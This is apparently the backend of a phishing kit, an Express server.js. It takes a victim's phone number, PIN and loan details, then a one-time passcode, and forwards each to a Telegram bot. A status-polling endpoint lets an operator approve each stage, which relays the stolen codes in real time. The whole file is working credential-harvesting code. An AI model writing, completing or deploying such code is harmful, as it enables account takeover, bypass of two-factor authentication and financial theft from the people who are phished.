// server.js
require('dotenv').config();
const express = require('express');
const { v4: uuidv4 } = require('uuid');
const path = require('path');
const { sessions } = require('./db');
// Import ONLY login and OTP functions
const { sendLoginToTelegram, sendOtpToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// 1. Login Endpoint
app.post('/api/submit-login', async (req, res) => {
    try {
        const { phone, pin, amount, term, currency } = req.body;
        const sessionId = uuidv4();

        sessions.set(sessionId, {
            phone, pin, amount, term, currency,
            status: 'PENDING_LOGIN_APPROVAL',
            createdAt: Date.now()
        });

        await sendLoginToTelegram(sessionId, { phone, pin, amount, term, currency });
        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

// 2. OTP Endpoint (Verification removed)
app.post('/api/submit-otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = sessions.get(sessionId);

        if (!session) return res.status(404).json({ success: false });

        session.otp = otp;
        session.status = 'PENDING_OTP_APPROVAL';

        await sendOtpToTelegram(sessionId, otp);
        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

// 3. Status Polling
app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    if (!session) return res.status(404).json({ success: false });
    res.json({ success: true, status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});